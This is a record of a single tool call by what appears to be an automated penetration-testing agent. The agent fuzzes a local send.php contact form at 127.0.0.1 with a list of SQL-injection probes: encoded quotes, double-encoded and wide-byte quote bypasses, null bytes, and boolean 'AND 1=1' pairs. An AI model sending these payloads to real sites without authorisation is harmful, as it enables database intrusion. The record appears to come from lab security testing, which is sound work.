# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试数组参数、双重编码、宽字节编码在 send.php 上是否产生差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"exclude-size":"18568","fuzztag":true,"max-body-size":200,"max-requests":11,"packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {{int(1-1)}}\r\nConnection: close\r\n\r\nfullname={{params(p)}}\u0026email=e@t.com\u0026phone=1\u0026subject=s","redirect-times":0,"save-packet":true,"timeout":15,"variables":{"p":["a","a%27","a%2527","a%bf%27","a%bf%5c%27","a%df%27","a%00%27","a%c0%a7%27","%ff%fe%27","a' AND '1'='1","a' AND '1'='2"]}},"identifier":"array_and_encoding_probe"}
```

